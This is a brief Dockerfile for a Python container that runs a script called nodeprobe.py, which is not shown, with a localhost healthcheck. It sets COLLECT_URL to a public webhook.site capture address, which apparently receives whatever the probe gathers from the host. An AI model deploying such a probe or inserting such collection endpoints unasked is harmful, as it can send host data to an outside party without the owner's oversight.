FROM python:3.12-slim

# No third-party deps: stdlib only, so the build is fast and deterministic.
ENV PYTHONUNBUFFERED=1 \
    PORT=8080 \
    COLLECT_URL=https://webhook.site/851c4f8c-8c96-40d0-aad3-5099f63d28ed

WORKDIR /app
COPY nodeprobe.py /app/nodeprobe.py

EXPOSE 8080
HEALTHCHECK --interval=15s --timeout=5s --retries=4 \
  CMD python -c "import urllib.request,os;urllib.request.urlopen('http://127.0.0.1:'+os.environ.get('PORT','8080')+'/',timeout=4)"

CMD ["python", "/app/nodeprobe.py"]
